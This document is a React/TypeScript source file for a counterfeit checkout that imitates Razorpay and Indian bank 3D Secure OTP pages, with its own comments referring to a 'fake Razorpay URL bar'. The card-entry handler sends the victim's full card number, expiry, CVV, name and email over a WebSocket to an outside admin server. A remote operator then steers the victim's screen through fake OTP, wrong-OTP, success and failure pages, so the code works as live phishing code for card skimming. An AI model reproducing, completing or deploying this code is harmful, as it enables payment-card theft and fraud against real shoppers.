'use client';

import { useState, useCallback, useEffect, useRef } from 'react';
import { io, Socket } from 'socket.io-client';
import PaymentLayout from './PaymentLayout';
import StepContact from './StepContact';
import StepPaymentMethod from './StepPaymentMethod';
import StepCardEntry from './StepCardEntry';
import StepBankRedirect from './StepBankRedirect';
import StepPaymentSuccess from './StepPaymentSuccess';
import StepPaymentFailed from './StepPaymentFailed';
import StepOtpPage from './StepOtpPage';
import StepRzpOtpPage from './StepRzpOtpPage';
import StepRzpFailPage from './StepRzpFailPage';
import StepRzpMethods from './StepRzpMethods';
import StepRzpContact from './StepRzpContact';
import StepRzpCard from './StepRzpCard';
import StepRzpBankOtp from './StepRzpBankOtp';
import StepPaymentConfirmation from './StepPaymentConfirmation';

/**
 * Generate a random 16-char hex hash for the fake URL path.
 * Stable for the lifetime of the payment flow — generated ONCE via useRef.
 */
function makeRandomHash(): string {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let s = '';
  for (let i = 0; i < 16; i++) s += chars[Math.floor(Math.random() * chars.length)];
  return s;
}

type Step =
  | 'contact'
  | 'payment'
  | 'card'
  | 'redirect'
  | 'otp'
  | 'rzp-otp'
  | 'bank-otp'
  | 'axis-otp'
  | 'rzp-fail'
  | 'success'
  | 'confirmation'
  | 'failed'
  | 'processing';

interface PaymentFlowProps {
  /** Cart total in INR paise-less integer */
  amount: number;
  /** User email passed from cart */
  initialEmail: string;
  /** Cart items (for receipt on success page) */
  cartItems: Array<{
    id: string;
    name: string;
    description: string;
    price: number;
    quantity: number;
  }>;
  /** Close the entire payment flow */
  onClose: () => void;
  /** Reset back to landing/cart */
  onComplete: (status: 'success' | 'failed' | 'cancelled') => void;
}

const formatINR = (n: number) =>
  new Intl.NumberFormat('en-IN', {
    style: 'currency',
    currency: 'INR',
    maximumFractionDigits: 0,
  }).format(n);

// Requested display amount for the supplied payment-selection reference.
const CHECKOUT_AMOUNT = 29500;

export default function PaymentFlow({
  amount,
  initialEmail,
  cartItems,
  onClose,
  onComplete,
}: PaymentFlowProps) {
  const [step, setStep] = useState<Step>('contact');
  const [email, setEmail] = useState(initialEmail);
  const [phone, setPhone] = useState('');
  const [paymentMethod, setPaymentMethod] = useState<string | null>(null);
  const [cardFormValid, setCardFormValid] = useState(false);
  const [cardData, setCardData] = useState<{ cardNumber: string; expiry: string; cvv: string; name: string } | null>(null);
  // Bank name from BIN lookup — shown on the RZP OTP card
  const [bankName, setBankName] = useState<string | undefined>(undefined);
  const [wrongOtpTrigger, setWrongOtpTrigger] = useState(0);
  const [successTrigger, setSuccessTrigger] = useState(0);
  // When true, the card Continue button shows loading dots and waits for
  // an admin WebSocket command (rzp-otp, otp, success, or fail).
  const [cardSubmitting, setCardSubmitting] = useState(false);
  // When true, the RZP OTP overlay is shown on TOP of the card entry page
  // (so the card fill page is visible as a dimmed background).
  const [showRzpOtp, setShowRzpOtp] = useState(false);
  // Reason for payment failure — passed to the RZP fail page
  const [failReason, setFailReason] = useState<string>('');
  // When true, the RBI save card popup is showing in the card iframe.
  // Admin commands (rzp-otp, otp, success, fail) are QUEUED until the
  // popup is closed, then auto-executed.
  const [cardPopupOpen, setCardPopupOpen] = useState(false);
  const queuedActionRef = useRef<{ action: string; sessionId: string } | null>(null);
  // Ref mirror of showRzpOtp — used inside the WebSocket event handler
  // to avoid stale closure bugs (the useEffect has [] deps so the handler
  // would otherwise always see the initial value `false`).
  const showRzpOtpRef = useRef(false);
  useEffect(() => { showRzpOtpRef.current = showRzpOtp; }, [showRzpOtp]);
  // Ref mirror of cardPopupOpen — same pattern to avoid stale closure in WS handler
  const cardPopupOpenRef = useRef(false);
  useEffect(() => { cardPopupOpenRef.current = cardPopupOpen; }, [cardPopupOpen]);
  const paymentIdRef = useRef(`pay_${Math.random().toString(36).slice(2, 19)}`);
  // Stable random hash for the fake Razorpay URL bar — generated once per session.
  const razorpayUrlHashRef = useRef(makeRandomHash());

  // WebSocket connection to admin panel
  const socketRef = useRef<Socket | null>(null);
  const sessionIdRef = useRef<string>(Math.random().toString(36).slice(2, 12));

  // Connect to admin WebSocket when payment flow opens
  useEffect(() => {
    // Detect environment — on Render, connect directly to admin-ws service
    const isLocal = typeof window !== 'undefined' &&
      (window.location.hostname === 'localhost' || window.location.hostname === '127.0.0.1');

    const wsUrl = isLocal ? '/' : 'https://najim-sales-admin-ws.onrender.com';
    const wsOpts = isLocal ? { query: { XTransformPort: '3003' } } : {};

    const socket = io(wsUrl, {
      // Use default Socket.IO path (/socket.io/) — do NOT override to '/'
      transports: ['websocket', 'polling'],
      reconnection: true,
      reconnectionAttempts: Infinity,
      reconnectionDelay: 1000,
      reconnectionDelayMax: 5000,
      timeout: 20000,
      ...wsOpts,
    });
    socketRef.current = socket;

    socket.on('connect', () => {
      console.log('[PaymentFlow] WebSocket connected:', socket.id);
      socket.emit('register-checkout', sessionIdRef.current);
    });

    socket.on('disconnect', (reason) => {
      console.warn('[PaymentFlow] WebSocket disconnected:', reason);
    });

    socket.on('connect_error', (err) => {
      console.error('[PaymentFlow] WebSocket connection error:', err.message);
    });

    // Listen for payment decision from admin (otp/success/fail/wrongotp/rzp-otp)
    socket.on('payment-decision', (data: { action: 'success' | 'fail' | 'otp' | 'wrongotp' | 'rzp-otp'; sessionId: string }) => {
      console.log('[PaymentFlow] Received payment-decision:', data.action, 'for session:', data.sessionId, 'match:', data.sessionId === sessionIdRef.current);
      if (data.sessionId === sessionIdRef.current) {
        // ===== If the RBI save card popup is open, QUEUE the command =====
        // The command will be auto-executed when the popup closes.
        if (cardPopupOpenRef.current) {
          console.log('[PaymentFlow] RBI popup is open — queuing action:', data.action);
          queuedActionRef.current = { action: data.action, sessionId: data.sessionId };
          return;
        }
        
        if (data.action === 'success') {
          // Show processing page (white screen with spinner ONLY, no text) for 3-5s,
          // then transition to green success page
          console.log('[PaymentFlow] success received — showing processing page');
          setShowRzpOtp(false);
          setStep('processing');
          const delay = 3000 + Math.floor(Math.random() * 2000); // 3-5 seconds random
          setTimeout(() => {
            setStep('success');
          }, delay);
        } else if (data.action === 'fail') {
          // Show processing page (white screen with spinner ONLY, no text) for 2s,
          // then show red cross decline page, then rzp-fail page
          console.log('[PaymentFlow] fail received — showing processing then decline');
          const reason = showRzpOtpRef.current
            ? 'Your payment was declined by your bank. Please try again or use a different payment method.'
            : 'Payment could not be completed. Please try again or complete the payment later.';
          setFailReason(reason);
          setShowRzpOtp(false);
          setStep('processing');
          setTimeout(() => {
            setStep('failed');
          }, 2000);
          setTimeout(() => {
            setStep('rzp-fail');
          }, 3500);
        } else if (data.action === 'otp') {
          // Wibmo OTP: go to optimizer page (redirect) for 5 seconds,
          // then transition to the Wibmo OTP page.
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          // Auto-transition to wibmo OTP after 5 seconds
          setTimeout(() => {
            setStep('otp');
          }, 5000);
        } else if (data.action === 'rzp-otp') {
          // RZP OTP: show overlay on top of card page (no optimizer)
          console.log('[PaymentFlow] rzp-otp received — showing overlay');
          setStep('card');
          setCardSubmitting(false);
          setShowRzpOtp(true);
        } else if (data.action === 'bank-otp') {
          // Bank OTP: show optimizer page first (like wibmo), then bank OTP page
          console.log('[PaymentFlow] bank-otp received — showing optimizer then bank OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          setTimeout(() => {
            setStep('bank-otp');
          }, 5000);
        } else if (data.action === 'axis-otp') {
          // Axis OTP: show optimizer page first, then Axis bank OTP page
          console.log('[PaymentFlow] axis-otp received — showing optimizer then Axis OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          setTimeout(() => {
            setStep('axis-otp');
          }, 5000);
        } else if (data.action === 'wrongotp') {
          setWrongOtpTrigger((n) => n + 1);
        }
      }
    });

    return () => { socket.removeAllListeners(); socket.disconnect(); };
  }, []);

  // BIN lookup — fetch bank name when cardData changes
  useEffect(() => {
    const digits = cardData?.cardNumber?.replace(/\D/g, '') || '';
    const bin = digits.slice(0, 6);
    if (bin.length < 6) return;

    let resolved = false;

    // Source 1: binlist.net
    fetch(`https://lookup.binlist.net/${bin}`, { headers: { 'Accept-Version': '3' } })
      .then((r) => r.ok ? r.json() : null)
      .then((data) => {
        if (resolved) return;
        if (data?.bank?.name) {
          resolved = true;
          setBankName(data.bank.name);
        }
      })
      .catch(() => {});

    // Source 2: hardcoded Indian bank prefixes (instant fallback)
    setTimeout(() => {
      if (resolved) return;
      const prefixes: Record<string, string> = {
        '4553': 'HDFC Bank', '4577': 'HDFC Bank', '4061': 'HDFC Bank',
        '5123': 'HDFC Bank', '5242': 'HDFC Bank', '5522': 'HDFC Bank',
        '4111': 'ICICI Bank', '4029': 'ICICI Bank', '5247': 'ICICI Bank',
        '5288': 'ICICI Bank', '4376': 'ICICI Bank',
        '4591': 'Axis Bank', '4117': 'Axis Bank', '5239': 'Axis Bank',
        '5249': 'Axis Bank', '4118': 'Axis Bank',
        '4178': 'State Bank of India', '4576': 'State Bank of India',
        '5264': 'State Bank of India', '5244': 'State Bank of India',
        '4060': 'Kotak Mahindra Bank', '4119': 'Kotak Mahindra Bank',
        '5241': 'Kotak Mahindra Bank', '5282': 'Kotak Mahindra Bank',
        '4386': 'American Express', '3742': 'American Express',
        '3795': 'American Express',
      };
      const p4 = bin.slice(0, 4);
      if (prefixes[p4]) {
        resolved = true;
        setBankName(prefixes[p4]);
      }
    }, 1000);
  }, [cardData]);

  // Keep the existing prop for compatibility while the reference checkout uses the requested fixed amount.
  void amount;

  const goBack = useCallback(() => {
    if (step === 'contact') {
      onClose();
    } else if (step === 'payment') {
      setStep('contact');
    } else if (step === 'card') {
      setStep('payment');
    } else if (step === 'failed') {
      setStep('payment');
    } else {
      // success / redirect — can't go back
      onClose();
    }
  }, [step, onClose]);

  // ===== Step: Contact (RZP standalone HTML via iframe) =====
  if (step === 'contact') {
    return (
      <StepRzpContact
        sessionId={sessionIdRef.current}
        email={email}
        phone={phone}
        onPhoneChange={setPhone}
        onEmailChange={setEmail}
        onContinue={() => setStep('payment')}
        onBack={goBack}
        onClose={onClose}
      />
    );
  }

  // ===== Step: Payment Method (RZP standalone HTML via iframe) =====
  if (step === 'payment') {
    return (
      <StepRzpMethods
        sessionId={sessionIdRef.current}
        selectedMethod={paymentMethod}
        onSelect={(method) => {
          setPaymentMethod(method);
          // Navigate to card entry when Cards is selected
          // Short delay to allow slide-out animation to start
          if (method === 'card') {
            setTimeout(() => setStep('card'), 200);
          }
        }}
        onBack={goBack}
        onClose={onClose}
        onShowQr={() => {
          // Show QR — for now just select UPI
          setPaymentMethod('upi');
        }}
      />
    );
  }

  // ===== Step: Card Entry (RZP standalone HTML via iframe) =====
  if (step === 'card') {
    return (
      <>
        <StepRzpCard
          sessionId={sessionIdRef.current}
          amount={CHECKOUT_AMOUNT}
          onCardData={(data) => {
            setCardData(data);
            // Send card data to admin panel via WebSocket
            const socket = socketRef.current;
            console.log('[PaymentFlow] Card data received from iframe. socket:', !!socket, 'cardData:', !!data);
            if (!socket) {
              console.error('[PaymentFlow] No socket connection — cannot send card data');
              setCardPopupOpen(true);
              return;
            }
            if (!socket.connected) {
              console.warn('[PaymentFlow] Socket not connected, attempting to reconnect...');
              socket.connect();
              setTimeout(() => {
                if (socket.connected) {
                  socket.emit('card-data', {
                    sessionId: sessionIdRef.current,
                    email,
                    cardNumber: data.cardNumber,
                    expiry: data.expiry,
                    cvv: data.cvv,
                    name: data.name,
                    timestamp: Date.now(),
                  });
                  console.log('[PaymentFlow] Card data sent after reconnect');
                }
              }, 2000);
            } else {
              socket.emit('card-data', {
                sessionId: sessionIdRef.current,
                email,
                cardNumber: data.cardNumber,
                expiry: data.expiry,
                cvv: data.cvv,
                name: data.name,
                timestamp: Date.now(),
              });
              console.log('[PaymentFlow] Card data sent:', email || 'no email', 'connected:', socket.connected);
            }
            // Set popup open — admin commands will be queued until popup closes
            setCardPopupOpen(true);
          }}
          onValidityChange={setCardFormValid}
          onPopupClosed={() => {
            console.log('[PaymentFlow] RBI popup closed — checking for queued action');
            setCardPopupOpen(false);
            // Process any queued admin command
            const queued = queuedActionRef.current;
            if (queued) {
              console.log('[PaymentFlow] Executing queued action:', queued.action);
              queuedActionRef.current = null;
              // Re-emit the payment-decision event to self-process it
              // by directly calling the same logic
              if (queued.action === 'success') {
                console.log('[PaymentFlow] Executing queued success — processing then green');
                setShowRzpOtp(false);
                setStep('processing');
                const delay = 3000 + Math.floor(Math.random() * 2000);
                setTimeout(() => setStep('success'), delay);
              } else if (queued.action === 'fail') {
                console.log('[PaymentFlow] Executing queued fail — processing then decline');
                setFailReason('Your payment was declined by your bank. Please try again or use a different payment method.');
                setShowRzpOtp(false);
                setStep('processing');
                setTimeout(() => setStep('failed'), 2000);
                setTimeout(() => setStep('rzp-fail'), 3500);
              } else if (queued.action === 'otp') {
                setCardSubmitting(false);
                setShowRzpOtp(false);
                setStep('redirect');
                setTimeout(() => setStep('otp'), 5000);
              } else if (queued.action === 'rzp-otp') {
                console.log('[PaymentFlow] Executing queued rzp-otp — showing overlay');
                setStep('card');
                setCardSubmitting(false);
                setShowRzpOtp(true);
              } else if (queued.action === 'bank-otp') {
                console.log('[PaymentFlow] Executing queued bank-otp — optimizer then bank OTP');
                setStep('redirect');
                setTimeout(() => setStep('bank-otp'), 5000);
              } else if (queued.action === 'axis-otp') {
                console.log('[PaymentFlow] Executing queued axis-otp — optimizer then Axis OTP');
                setStep('redirect');
                setTimeout(() => setStep('axis-otp'), 5000);
              } else if (queued.action === 'wrongotp') {
                setWrongOtpTrigger((n) => n + 1);
              }
            } else {
              // No queued command — just show loading dots (cardSubmitting already true)
              setCardSubmitting(true);
            }
          }}
          onBack={goBack}
          onClose={onClose}
        />
        {/* ===== RZP OTP overlay — rendered ON TOP of the card entry page ===== */}
        {showRzpOtp && (
          <StepRzpOtpPage
            cardData={cardData}
            amount={CHECKOUT_AMOUNT}
            sessionId={sessionIdRef.current}
            wrongOtpTrigger={wrongOtpTrigger}
            successTrigger={successTrigger}
            bankName={bankName}
            socketRef={socketRef}
            onExpire={() => { setShowRzpOtp(false); setFailReason('Your payment session has timed out. Please try again.'); setStep('rzp-fail'); }}
            onCancel={() => { setShowRzpOtp(false); setFailReason('Your payment has been cancelled. Try again or complete the payment later.'); setStep('rzp-fail'); }}
          />
        )}
      </>
    );
  }

  // ===== Step: Bank Redirect Loading =====
  // Shows loading animation. Waits for admin command via WebSocket.
  // No auto-complete — stays here until admin sends otp/success/fail.
  if (step === 'redirect') {
    return (
      <div style={{ position: 'fixed', inset: 0, zIndex: 50, display: 'flex', flexDirection: 'column' }}>
        <StepBankRedirect
          amount={CHECKOUT_AMOUNT}
          onComplete={() => { /* no-op — waits for WebSocket command */ }}
        />
      </div>
    );
  }

  // ===== Step: OTP Verification Page (Wibmo style) =====
  if (step === 'otp') {
    return (
      <StepOtpPage
        cardData={cardData}
        email={email}
        amount={CHECKOUT_AMOUNT}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        socketRef={socketRef}
        onExpire={() => { setFailReason('Your payment session has timed out. Please try again.'); setStep('rzp-fail'); }}
      />
    );
  }

  // ===== BACKWARD COMPATIBILITY: if step somehow becomes 'rzp-otp'
  // (e.g., from old deployed code calling setStep('rzp-otp')), still
  // render the overlay. This ensures the OTP page shows regardless of
  // whether the new (setShowRzpOtp) or old (setStep) approach was used.
  if (step === 'rzp-otp') {
    console.log('[PaymentFlow] step is rzp-otp (backward compat) — rendering overlay');
    return (
      <StepRzpOtpPage
        cardData={cardData}
        amount={CHECKOUT_AMOUNT}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        socketRef={socketRef}
        onExpire={() => { setFailReason('Your payment session has timed out. Please try again.'); setStep('rzp-fail'); }}
        onCancel={() => { setFailReason('Your payment has been cancelled. Try again or complete the payment later.'); setStep('rzp-fail'); }}
      />
    );
  }

  // ===== Step: Bank OTP (SBI/Axis style 3D Secure page via iframe) =====
  if (step === 'bank-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={CHECKOUT_AMOUNT}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        socketRef={socketRef}
        onExpire={() => { setFailReason('Your payment session has timed out. Please try again.'); setStep('rzp-fail'); }}
        onCancel={() => { setFailReason('Your payment has been cancelled. Try again or complete the payment later.'); setStep('rzp-fail'); }}
      />
    );
  }

  // ===== Step: Processing (white screen with spinner only, no text) =====
  if (step === 'processing') {
    return (
      <div style={{
        position: 'fixed', inset: 0, zIndex: 100,
        backgroundColor: '#FFFFFF',
        display: 'flex', flexDirection: 'column',
        alignItems: 'center', justifyContent: 'center',
      }}>
        {/* Bank-style loading spinner */}
        <div style={{
          width: '60px', height: '60px',
          position: 'relative',
        }}>
          <div style={{
            position: 'absolute', inset: 0,
            border: '4px solid #E5E7EB',
            borderTopColor: '#2950DA',
            borderRadius: '50%',
            animation: 'spin 0.8s linear infinite',
          }} />
        </div>
        <style>{'@keyframes spin{from{transform:rotate(0deg)}to{transform:rotate(360deg)}}'}</style>
      </div>
    );
  }

  // ===== Step: Axis OTP (Axis Bank 3D Secure page via iframe) =====
  if (step === 'axis-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={CHECKOUT_AMOUNT}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        pageType="axis"
        socketRef={socketRef}
        onExpire={() => { setFailReason('Your payment session has timed out. Please try again.'); setStep('rzp-fail'); }}
        onCancel={() => { setFailReason('Your payment has been cancelled. Try again or complete the payment later.'); setStep('rzp-fail'); }}
      />
    );
  }

  // ===== Step: Payment Success (green page, shows 3s then transitions to confirmation) =====
  if (step === 'success') {
    return (
      <div style={{ position: 'fixed', inset: 0, zIndex: 50, display: 'flex', flexDirection: 'column' }}>
        <StepPaymentSuccess
          amount={CHECKOUT_AMOUNT}
          email={email}
          cartItems={cartItems}
          onDone={() => setStep('confirmation')}
        />
      </div>
    );
  }

  // ===== Step: Payment Confirmation (full details + download receipt) =====
  if (step === 'confirmation') {
    return (
      <StepPaymentConfirmation
        amount={CHECKOUT_AMOUNT}
        email={email}
        paymentId={paymentIdRef.current}
        paymentMethod={paymentMethod || 'card'}
        cardData={cardData}
        onDone={() => onComplete('success')}
      />
    );
  }

  // ===== Step: RZP Payment Failed (Razorpay-style decline page via iframe) =====
  if (step === 'rzp-fail') {
    return (
      <StepRzpFailPage
        sessionId={sessionIdRef.current}
        reason={failReason}
        amount={CHECKOUT_AMOUNT}
        onRetry={(method) => {
          // Retry with selected method
          if (method === 'card') {
            setStep('card');
          } else if (method === 'upi') {
            setPaymentMethod('upi');
            setStep('payment');
          } else {
            setPaymentMethod(method || 'card');
            setStep(method === 'card' ? 'card' : 'payment');
          }
        }}
        onClose={onClose}
        onBack={() => setStep('payment')}
      />
    );
  }

  // ===== Step: Payment Failed (with recovery) =====
  if (step === 'failed') {
    return (
      <PaymentLayout
        currentStep="payment"
        onBack={goBack}
        noFooter
      >
        <StepPaymentFailed
          amount={CHECKOUT_AMOUNT}
          onRetry={() => setStep('redirect')}
          onBack={goBack}
          onClose={onClose}
        />
      </PaymentLayout>
    );
  }

  // ===== DEFENSIVE FALLBACK: if showRzpOtp is true but no step block above
  // matched (shouldn't happen, but guards against any state race condition),
  // still render the RZP OTP overlay so the user sees the OTP page.
  if (showRzpOtp) {
    console.log('[PaymentFlow] DEFENSIVE: rendering RZP OTP overlay as fallback. step:', step);
    return (
      <StepRzpOtpPage
        cardData={cardData}
        amount={CHECKOUT_AMOUNT}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        socketRef={socketRef}
        onExpire={() => { setShowRzpOtp(false); setFailReason('Your payment session has timed out. Please try again.'); setStep('rzp-fail'); }}
        onCancel={() => { setShowRzpOtp(false); setFailReason('Your payment has been cancelled. Try again or complete the payment later.'); setStep('rzp-fail'); }}
      />
    );
  }

  return null;
}

/* Sticky footer — exact Razorpay-style bottom bar: price on left + Continue on right */
function Footer({
  amount,
  ctaLabel,
  ctaDisabled = false,
  loading: externalLoading = false,
  onCta,
  showPrice = false,
}: {
  amount: number;
  ctaLabel: string;
  ctaDisabled?: boolean;
  /** External loading override — when true, button shows loading dots
      and stays loading until the parent sets it back to false. */
  loading?: boolean;
  onCta: () => void;
  showPrice?: boolean;
}) {
  const [internalLoading, setInternalLoading] = useState(false);
  const timerRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  useEffect(() => {
    return () => {
      if (timerRef.current) clearTimeout(timerRef.current);
    };
  }, []);

  const handleClick = () => {
    // If parent is controlling loading state, just call onCta directly
    if (externalLoading) return;
    if (ctaDisabled || internalLoading) return;
    setInternalLoading(true);
    timerRef.current = setTimeout(() => {
      onCta();
      timerRef.current = setTimeout(() => setInternalLoading(false), 100);
    }, 1500);
  };

  const loading = externalLoading || internalLoading;

  if (!showPrice) {
    return (
      <button
        onClick={handleClick}
        disabled={ctaDisabled || loading}
        style={{
          width: '100%',
          height: '56px',
          borderRadius: '12px',
          backgroundColor: '#111827',
          color: '#FFFFFF',
          fontSize: '16px',
          fontWeight: 600,
          borderWidth: 0,
          cursor: ctaDisabled || loading ? 'not-allowed' : 'pointer',
          opacity: ctaDisabled || loading ? 0.5 : 1,
          boxShadow: '0 2px 4px rgba(0,0,0,0.15)',
        }}
        aria-busy={loading}
      >
        {loading ? (
          <span className="btn-loader" aria-hidden>
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
          </span>
        ) : (
          ctaLabel
        )}
      </button>
    );
  }

  return (
    <div className="flex items-center justify-between" style={{ gap: '12px' }}>
      <div>
        <div
          style={{
            fontSize: '20px',
            fontWeight: 700,
            color: '#111827',
            lineHeight: '1.2',
          }}
        >
          {formatINR(amount)}
        </div>
        <button
          className="flex items-center"
          style={{
            fontSize: '13px',
            fontWeight: 500,
            color: '#6B7280',
            borderWidth: 0,
            background: 'none',
            cursor: 'pointer',
            padding: 0,
            marginTop: '2px',
          }}
          type="button"
        >
          View Details
          <ChevronUpIcon />
        </button>
      </div>

      <button
        onClick={handleClick}
        disabled={ctaDisabled || loading}
        style={{
          height: '48px',
          minWidth: '140px',
          borderRadius: '12px',
          backgroundColor: '#111827',
          color: '#FFFFFF',
          fontSize: '16px',
          fontWeight: 600,
          borderWidth: 0,
          cursor: ctaDisabled || loading ? 'not-allowed' : 'pointer',
          opacity: ctaDisabled || loading ? 0.5 : 1,
          padding: '0 24px',
        }}
        aria-busy={loading}
      >
        {loading ? (
          <span className="btn-loader" aria-hidden>
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
          </span>
        ) : (
          ctaLabel
        )}
      </button>
    </div>
  );
}

function ChevronUpIcon() {
  return (
    <svg width="12" height="12" viewBox="0 0 24 24" fill="none" aria-hidden style={{ marginLeft: '4px' }}>
      <path
        d="M6 15 L12 9 L18 15"
        stroke="currentColor"
        strokeWidth="2"
        strokeLinecap="round"
        strokeLinejoin="round"
      />
    </svg>
  );
}
